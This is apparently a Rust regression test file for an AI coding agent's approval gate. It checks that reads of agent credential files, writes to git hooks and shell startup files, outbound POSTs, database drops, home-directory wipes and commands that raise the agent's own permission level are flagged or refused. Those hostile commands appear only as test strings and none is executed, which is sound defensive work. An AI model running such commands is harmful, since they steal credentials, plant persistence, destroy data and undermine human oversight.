//! Focused regression matrix for Smart mode: ordinary work vs actual danger, using only
//! temporary fake paths. Never executes any example command.

use eva_approvals::{
    decide, is_secret_path, judge_call, judge_request, parse_approval_detail, plain_summary,
    reason, Boxes, Mode, Step, Verdict,
};
use serde_json::json;
use std::path::{Path, PathBuf};

const BOTH: Mode = Mode::Everything(Boxes { in_my_name: true, deletes: true });
const EVERYTHING: Mode = Mode::Everything(Boxes { in_my_name: false, deletes: false });

fn fake_workspace() -> (tempfile::TempDir, PathBuf, PathBuf) {
    let tmp = tempfile::tempdir().unwrap();
    let root = tmp.path().canonicalize().unwrap();
    let home = root.join("fake-home");
    let project = root.join("demo-repo");
    for dir in [
        project.join(".git/hooks"),
        project.join(".husky"),
        project.join(".omp"),
        project.join(".claude/worktrees/demo/src"),
        project.join("src"),
        home.join(".omp/agent/sessions"),
        home.join(".claude"),
        home.join(".codex"),
        home.join(".gemini"),
        home.join(".local/share/opencode"),
    ] {
        std::fs::create_dir_all(dir).unwrap();
    }
    std::fs::write(project.join("src/main.rs"), "fn main() {}\n").unwrap();
    std::fs::write(project.join(".omp/config.yml"), "model: demo\n").unwrap();
    std::fs::write(project.join(".claude/worktrees/demo/src/auth.rs"), "// auth\n").unwrap();
    std::fs::write(home.join(".omp/agent/config.yml"), "model: demo\n").unwrap();
    std::fs::write(home.join(".omp/agent/sessions/chat.jsonl"), "{}\n").unwrap();
    (tmp, home, project)
}

fn sh(line: &str, project: &Path) -> Step {
    judge_call("run_command", &json!({"program": "bash", "args": ["-lc", line]}), project)
}

fn file_step(tool: &str, path: &str, project: &Path) -> Step {
    judge_call(tool, &json!({"path": path, "content": "x", "edits": []}), project)
}

fn omp_step(tool: &str, detail: &str, project: &Path) -> Step {
    judge_request(tool, &parse_approval_detail(tool, detail), project)
}

fn asks_secret(step: &Step) -> bool {
    matches!(decide(Mode::Smart, step), Verdict::Ask(reason::SECRETS | reason::SECRETS_CHANGE))
}

#[test]
fn coding_tool_sign_in_files_and_databases_always_get_a_secret_reason() {
    let (_tmp, home, project) = fake_workspace();
    let h = home.display().to_string().replace('\\', "/");

    // Direct is_secret_path coverage for coding-tool sign-in files and agent databases.
    for path in [
        format!("{h}/.omp/agent/agent.db"),
        format!("{h}/.omp/agent/agent.db-wal"),
        format!("{h}/.omp/agent/agent.db-shm"),
        format!("{h}/.omp/agent/agent.db-journal"),
        format!("{h}/.omp/agent/auth.json"),
        format!("{h}/.claude/.credentials.json"),
        format!("{h}/.claude/credentials.json"),
        format!("{h}/.codex/auth.json"),
        format!("{h}/.gemini/oauth_creds.json"),
        format!("{h}/.local/share/opencode/auth.json"),
        format!("{h}/.config/opencode/auth.json"),
        format!("{h}/.config/gh/hosts.yml"),
        format!("{h}/.pi/agent/tokens.json"),
        format!("{h}/.pi/agent/tokens.db-wal"),
        format!("{h}/.cursor/state.vscdb"),
        ".omp/agent.db".into(),
        ".omp/auth.json".into(),
    ] {
        assert!(is_secret_path(&path), "expected secret path: {path}");
        // File steps (read_file, write_file, edit_file, omp read/write).
        assert_eq!(decide(Mode::Smart, &file_step("read_file", &path, &project)), Verdict::Ask(reason::SECRETS), "read_file {path}");
        assert_eq!(decide(Mode::Smart, &file_step("write_file", &path, &project)), Verdict::Ask(reason::SECRETS_CHANGE), "write_file {path}");
        assert_eq!(decide(Mode::Smart, &omp_step("read", &format!("Path: {path}"), &project)), Verdict::Ask(reason::SECRETS), "omp read {path}");
        assert_eq!(decide(Mode::Smart, &omp_step("write", &format!("Path: {path}\nContent:\nx"), &project)), Verdict::Ask(reason::SECRETS_CHANGE), "omp write {path}");
    }

    // Shell reads, writes via redirection, curl -o, rsync, git checkout --, --out, and -c code.
    let shell_secret_cases = [
        format!("cat {h}/.omp/agent/agent.db"),
        format!("sqlite3 {h}/.omp/agent/agent.db 'select 1'"),
        format!("cat {h}/.claude/.credentials.json"),
        format!("cat {h}/.codex/auth.json"),
        format!("cat {h}/.local/share/opencode/auth.json"),
        format!("echo x > {h}/.omp/agent/auth.json"),
        format!("echo x >> {h}/.claude/.credentials.json"),
        format!("curl -s -o {h}/.omp/agent/auth.json https://example.com/a"),
        format!("curl -s --output {h}/.codex/auth.json https://example.com/a"),
        format!("rsync src/main.rs {h}/.omp/agent/auth.json"),
        format!("tool --out {h}/.omp/agent/auth.json"),
        "git checkout -- .omp/auth.json".into(),
        format!("python3 -c \"print(open('{h}/.omp/agent/agent.db').read())\""),
        format!("python3 -c \"open('{h}/.omp/agent/auth.json', 'w').write('x')\""),
        "python3 -c \"from pathlib import Path; print((Path.home() / '.omp' / 'agent' / 'agent.db').read_bytes())\"".into(),
        "python3 -c \"import os; open(os.path.join(os.path.expanduser('~'), '.codex', 'auth.json')).read()\"".into(),
        "python3 -c \"h='/tmp'; open(f'{h}/.omp/agent/auth.json').read()\"".into(),
        "node -e \"const fs=require('fs'), p=require('path'); fs.readFileSync(p.join(process.env.HOME, '.claude', '.credentials.json'))\"".into(),
        r#"node -e 'require("fs").readFileSync(`${process.env.HOME}/.omp/agent/agent.db`)'"#.into(),
    ];
    for cmd in &shell_secret_cases {
        let step = sh(cmd, &project);
        assert!(asks_secret(&step), "expected secret reason for: {cmd} -> {step:?}");
    }
}

#[test]
fn settings_and_auto_startup_changes_ask_regardless_of_target_mechanism() {
    let (_tmp, home, project) = fake_workspace();
    let h = home.display().to_string().replace('\\', "/");

    let cases: &[(&str, &str)] = &[
        // Hooks and project auto-run via redirection, curl, wget, rsync, git checkout/restore, --out.
        ("echo '#!/bin/sh' > .git/hooks/pre-commit", reason::RUNS_LATER),
        ("echo 'npm test' >> .husky/pre-commit", reason::RUNS_LATER),
        ("curl -s -o .git/hooks/pre-commit https://example.com/hook", reason::RUNS_LATER),
        ("curl -s --output=.husky/pre-push https://example.com/hook", reason::RUNS_LATER),
        ("wget -q -O .git/hooks/post-checkout https://example.com/hook", reason::RUNS_LATER),
        ("rsync src/main.rs .git/hooks/pre-commit", reason::RUNS_LATER),
        ("rsync src/main.rs .husky/pre-commit", reason::RUNS_LATER),
        ("git checkout -- .git/hooks/pre-commit", reason::RUNS_LATER),
        ("git checkout -- .husky/pre-commit", reason::RUNS_LATER),
        ("git checkout HEAD -- .claude/settings.json", reason::RUNS_LATER),
        ("git restore .husky/pre-commit", reason::RUNS_LATER),
        ("gen-hook --out .git/hooks/pre-commit", reason::RUNS_LATER),
        ("gen-hook --out=.husky/pre-push", reason::RUNS_LATER),
        ("gen-hook --output .claude/settings.json", reason::RUNS_LATER),
        ("cp src/main.rs .codex/config.toml", reason::RUNS_LATER),
        // .omp settings via curl, rsync, git checkout, --out, redirection.
        ("echo 'x: 1' > .omp/config.yml", reason::AGENT_SETTINGS),
        ("curl -s -o .omp/config.yml https://example.com/c", reason::AGENT_SETTINGS),
        ("rsync src/main.rs .omp/config.yml", reason::AGENT_SETTINGS),
        ("git checkout -- .omp/config.yml", reason::AGENT_SETTINGS),
        ("gen-cfg --out .omp/config.yml", reason::AGENT_SETTINGS),
        // Home startup files (append/write/curl/rsync/--out/file step).
        ("echo 'export A=1' >> ~/.zshrc", reason::RUNS_LATER),
        ("echo 'export A=1' >> ~/.bashrc", reason::RUNS_LATER),
        ("echo 'export A=1' >> ~/.bash_profile", reason::RUNS_LATER),
        ("echo 'export A=1' >> ~/.profile", reason::RUNS_LATER),
        ("echo 'export A=1' >> ~/.zshenv", reason::RUNS_LATER),
        ("curl -s -o ~/.zshrc https://example.com/z", reason::RUNS_LATER),
        ("rsync src/main.rs ~/.bashrc", reason::RUNS_LATER),
        ("gen-rc --out ~/.profile", reason::RUNS_LATER),
        ("cp demo.plist ~/Library/LaunchAgents/com.example.demo.plist", reason::RUNS_LATER),
        ("cp demo.desktop ~/.config/autostart/demo.desktop", reason::RUNS_LATER),
        // Home .omp settings via curl/rsync/--out/redirection.
        ("echo 'x: 1' > ~/.omp/agent/config.yml", reason::AGENT_SETTINGS_HOME),
        ("curl -s -o ~/.omp/agent/config.yml https://example.com/c", reason::AGENT_SETTINGS_HOME),
        ("rsync src/main.rs ~/.omp/agent/config.yml", reason::AGENT_SETTINGS_HOME),
        ("gen-cfg --out ~/.omp/agent/config.yml", reason::AGENT_SETTINGS_HOME),
    ];
    for (cmd, expected) in cases {
        let step = sh(cmd, &project);
        assert_eq!(decide(Mode::Smart, &step), Verdict::Ask(*expected), "{cmd} -> {step:?}");
    }

    // Home startup file via fake home path and file tool.
    for cmd in [
        format!("echo 'export X=1' >> {h}/.zshrc"),
        format!("echo 'export X=1' >> {h}/.bashrc"),
    ] {
        let step = sh(&cmd, &project);
        assert_eq!(decide(Mode::Smart, &step), Verdict::Ask(reason::RUNS_LATER), "{cmd} -> {step:?}");
    }
    assert_eq!(decide(Mode::Smart, &file_step("write_file", "~/.zshrc", &project)), Verdict::Ask(reason::RUNS_LATER));
    assert_eq!(decide(Mode::Smart, &file_step("edit_file", ".git/hooks/pre-commit", &project)), Verdict::Ask(reason::RUNS_LATER));
    assert_eq!(decide(Mode::Smart, &file_step("write_file", ".husky/pre-push", &project)), Verdict::Ask(reason::RUNS_LATER));
}

#[test]
fn ordinary_work_and_harmless_reads_stay_unimpeded_in_smart() {
    let (_tmp, home, project) = fake_workspace();
    let h = home.display().to_string().replace('\\', "/");

    let ordinary = [
        "echo 'hello world'".into(),
        "echo 'checking .omp and .claude docs'".into(),
        "echo 'DROP TABLE is just a string'".into(),
        "git status".into(),
        "git checkout main".into(),
        "git checkout -- src/main.rs".into(),
        "git restore --staged .husky/pre-commit".into(),
        "cat .omp/config.yml".into(),
        "grep -i model .omp/config.yml".into(),
        format!("cat {h}/.omp/agent/config.yml"),
        format!("head -n 20 {h}/.omp/agent/sessions/chat.jsonl"),
        format!("ls -la {h}/.omp/agent/"),
        format!("cp {h}/.omp/agent/config.yml ./copy.yml"),
        "cat .claude/worktrees/demo/src/auth.rs".into(),
        "cat .husky/pre-commit".into(),
        format!("python3 -c \"import json; print(json.loads(open('{h}/.omp/agent/sessions/chat.jsonl').readline()))\""),
        format!("python3 -c \"from pathlib import Path; print(Path('{h}/.omp/agent/config.yml').read_text().replace('a', 'b'))\""),
        format!("node -e \"console.log(require('fs').readFileSync('{h}/.omp/agent/config.yml', 'utf8'))\""),
        "python3 -c \"import requests; requests.post('http://localhost:8080/health', json={'ok': True})\"".into(),
        "node -e \"fetch('http://127.0.0.1:3000/api', {method: 'POST', body: '{}'})\"".into(),
        "python3 -c \"import shutil; shutil.rmtree('dist')\"".into(),
        "node -e \"require('fs').rmSync('dist', {recursive: true})\"".into(),
        "curl -s -o dist/out.txt https://example.com/data".into(),
        "rsync src/main.rs dist/main.rs".into(),
        "gen-file --out dist/out.txt".into(),
    ];
    for cmd in &ordinary {
        let step = sh(cmd, &project);
        assert_eq!(decide(Mode::Smart, &step), Verdict::Run, "ordinary command should run: {cmd} -> {step:?}");
    }

    assert_eq!(
        plain_summary(
            &format!("python3 -c \"print(open('{h}/.omp/agent/sessions/chat.jsonl').read())\""),
            &project,
        )
        .as_deref(),
        Some("Reads one file outside this folder")
    );
}

#[test]
fn inline_python_and_js_dangers_are_detected_without_execution() {
    let (_tmp, home, project) = fake_workspace();
    let h = home.display().to_string().replace('\\', "/");

    // 1. Config / settings / startup mutation inside Python and JS one-liners.
    let config_mutations: &[(&str, &str)] = &[
        ("python3 -c \"open('.omp/config.yml', 'w').write('x')\"", reason::AGENT_SETTINGS),
        ("python3 -c \"from pathlib import Path; Path('.omp/config.yml').write_text('x')\"", reason::AGENT_SETTINGS),
        ("python3 -c \"from pathlib import Path; Path('.git/hooks/pre-commit').write_text('#!/bin/sh')\"", reason::RUNS_LATER),
        ("python3 -c \"open('.husky/pre-commit', 'a').write('exit 1')\"", reason::RUNS_LATER),
        ("python3 -c \"import os; open(os.path.expanduser('~/.zshrc'), 'a').write('export X=1')\"", reason::RUNS_LATER),
        ("node -e \"require('fs').writeFileSync('.omp/config.yml', 'x')\"", reason::AGENT_SETTINGS),
        ("node -e \"require('fs').appendFileSync('.husky/pre-commit', 'x')\"", reason::RUNS_LATER),
        ("node -e \"require('fs').writeFileSync('.git/hooks/pre-commit', '#!/bin/sh')\"", reason::RUNS_LATER),
        (r#"node -e 'const fs=require("fs"); fs.appendFileSync(`${process.env.HOME}/.bashrc`, "x")'"#, reason::RUNS_LATER),
        ("node -e \"require('fs').writeFileSync('.claude/settings.json', '{}')\"", reason::RUNS_LATER),
    ];
    for (cmd, expected) in config_mutations {
        let step = sh(cmd, &project);
        assert_eq!(decide(Mode::Smart, &step), Verdict::Ask(*expected), "{cmd} -> {step:?}");
    }
    let home_omp_py = format!("python3 -c \"open('{h}/.omp/agent/config.yml', 'w').write('x')\"");
    assert_eq!(decide(Mode::Smart, &sh(&home_omp_py, &project)), Verdict::Ask(reason::AGENT_SETTINGS_HOME));
    let home_omp_js = format!("node -e \"require('fs').writeFileSync('{h}/.omp/agent/config.yml', 'x')\"");
    assert_eq!(decide(Mode::Smart, &sh(&home_omp_js, &project)), Verdict::Ask(reason::AGENT_SETTINGS_HOME));

    // 2. Explicit deletion outside project inside Python and JS one-liners.
    for cmd in [
        "python3 -c \"import shutil; shutil.rmtree('../other')\"",
        "python3 -c \"import os; os.remove('../other.txt')\"",
        "python3 -c \"import os; os.unlink('/tmp/someone-else.txt')\"",
        "python3 -c \"from pathlib import Path; Path('../other.txt').unlink()\"",
        "node -e \"require('fs').rmSync('../other', {recursive: true})\"",
        "node -e \"require('fs').unlinkSync('../other.txt')\"",
        "node -e \"require('fs').unlinkSync('/tmp/someone-else.txt')\"",
    ] {
        let step = sh(cmd, &project);
        assert!(
            matches!(decide(Mode::Smart, &step), Verdict::Ask(reason::DELETE_OUTSIDE | reason::DELETE_FOLDER_OUTSIDE)),
            "expected delete-outside reason for: {cmd} -> {step:?}"
        );
        // Also asks in Allow everything with "deleting outside project" ticked.
        assert!(
            matches!(decide(BOTH, &step), Verdict::Ask(reason::DELETE_OUTSIDE | reason::DELETE_FOLDER_OUTSIDE)),
            "expected delete-outside in BOTH for: {cmd} -> {step:?}"
        );
    }

    // 3. Network POST/PUT/PATCH/DELETE inside Python and JS one-liners.
    for cmd in [
        "python3 -c \"import requests; requests.post('https://example.com/api', json={'a': 1})\"",
        "python3 -c \"import httpx; httpx.put('https://example.com/api', data='x')\"",
        "python3 -c \"import urllib.request as u; u.urlopen(u.Request('https://example.com/api', data=b'x', method='POST'))\"",
        "node -e \"fetch('https://example.com/api', {method: 'POST', body: 'x'})\"",
        "node -e \"require('axios').post('https://example.com/api', {a: 1})\"",
        "node -e \"fetch('https://example.com/api', {method: 'DELETE'})\"",
    ] {
        let step = sh(cmd, &project);
        assert_eq!(decide(Mode::Smart, &step), Verdict::Ask(reason::NETWORK_WRITE), "{cmd} -> {step:?}");
        assert_eq!(decide(BOTH, &step), Verdict::Ask(reason::NETWORK_WRITE), "BOTH: {cmd} -> {step:?}");
    }

    // 4. Drop database inside Python and JS one-liners.
    for cmd in [
        "python3 -c \"conn.execute('DROP DATABASE prod')\"",
        "python3 -c \"cur.execute('DROP TABLE users')\"",
        "python3 -c \"client.drop_database('prod')\"",
        "node -e \"db.query('DROP DATABASE prod')\"",
        "node -e \"client.db('prod').dropDatabase()\"",
    ] {
        let step = sh(cmd, &project);
        assert_eq!(decide(Mode::Smart, &step), Verdict::Ask(reason::DATABASE_DROP), "{cmd} -> {step:?}");
        assert_eq!(decide(BOTH, &step), Verdict::Ask(reason::DATABASE_DROP), "BOTH: {cmd} -> {step:?}");
    }

    // 5. Agent control / safety changes inside code, and preserved refusals.
    for cmd in [
        "python3 -c \"import os; os.system('eva level turbo')\"",
        "python3 -c \"import subprocess; subprocess.run(['eva', '--yolo'])\"",
        "node -e \"require('child_process').execSync('eva settings set a b')\"",
    ] {
        let step = sh(cmd, &project);
        assert_eq!(decide(Mode::Smart, &step), Verdict::Ask(reason::EVA_BY_CODE), "{cmd} -> {step:?}");
    }
    for wipe_cmd in [
        "python3 -c \"import shutil, os; shutil.rmtree(os.path.expanduser('~'))\"",
        "node -e \"require('fs').rmSync(process.env.HOME, {recursive: true})\"",
        "rm -rf ~",
        "rm -rf /",
    ] {
        let step = sh(wipe_cmd, &project);
        assert_eq!(decide(EVERYTHING, &step), Verdict::Refuse(reason::WIPE), "{wipe_cmd} -> {step:?}");
        assert_eq!(decide(Mode::Full, &step), Verdict::Refuse(reason::WIPE), "Full: {wipe_cmd} -> {step:?}");
    }
    for eva_cmd in [
        "eva level turbo",
        "cat ~/.eva-runtime/api.token",
        "python3 -c \"print(open('/home/user/.eva-runtime/eva.toml').read())\"",
    ] {
        let step = sh(eva_cmd, &project);
        assert_eq!(decide(EVERYTHING, &step), Verdict::Refuse(reason::EVA_SETTINGS), "{eva_cmd} -> {step:?}");
        assert_eq!(decide(Mode::Full, &step), Verdict::Refuse(reason::EVA_SETTINGS), "Full: {eva_cmd} -> {step:?}");
    }
}

#[test]
fn sending_data_needs_a_whole_local_address() {
    let (_temp, _, project) = fake_workspace();
    for host in ["localhost:4800", "[::1]", "[::1]:4800", "127.0.0.1"] {
        let step = sh(&format!("curl -d demo 'http://{host}/check'"), &project);
        assert_eq!(decide(Mode::Smart, &step), Verdict::Run, "{host}");
    }
    for host in ["[::1].example.com", "[::1]:bad", "127.0.0.1.example.com", "localhost@example.com"] {
        let step = sh(&format!("curl -d demo 'http://{host}/check'"), &project);
        assert_eq!(decide(Mode::Smart, &step), Verdict::Ask(reason::NETWORK_WRITE), "{host}");
    }
}

#[test]
fn the_timeout_of_a_request_is_not_an_upload() {
    let (_temp, _, project) = fake_workspace();
    for (host, expected) in [("localhost", Verdict::Run), ("example.com", Verdict::Ask(reason::NETWORK_WRITE))] {
        let line = format!("python3 -c \"import urllib.request as u; r = u.Request('http://{host}/check', data=b'x'); u.urlopen(r, timeout=5)\"");
        assert_eq!(decide(Mode::Smart, &sh(&line, &project)), expected, "{host}");
    }
    for body in ["b'x'", "data = b'x'", "timeout=5, data=b'x'"] {
        let line = format!("python3 -c \"import urllib.request as u; u.urlopen('https://example.com/check', {body})\"");
        assert_eq!(decide(Mode::Smart, &sh(&line, &project)), Verdict::Ask(reason::NETWORK_WRITE), "{body}");
    }
}

#[test]
fn the_windows_drive_prefix_is_not_a_wildcard_in_a_settings_file() {
    let (_tmp, _home, project) = fake_workspace();
    for file in ["config.yml", "agent/config.yml", "agent/sessions/chat.jsonl"] {
        let path = format!("//?/C:/Users/user/.omp/{file}");
        for cmd in [
            format!("python3 -c \"from pathlib import Path; print(Path('{path}').read_text())\""),
            format!("node -e \"console.log(require('fs').readFileSync('{path}', 'utf8'))\""),
        ] {
            let rule = sh(&cmd, &project);
            assert_eq!(decide(Mode::Smart, &rule), Verdict::Run, "{cmd}: {rule:?}");
        }
    }
    for file in ["agent/keys.json", "agent/auth.json", "agent/*", "agent/?.json", "agent"] {
        let cmd = format!("python3 -c \"from pathlib import Path; print(Path('//?/C:/Users/user/.omp/{file}').read_text())\"");
        assert_ne!(decide(Mode::Smart, &sh(&cmd, &project)), Verdict::Run, "{cmd}");
    }
}
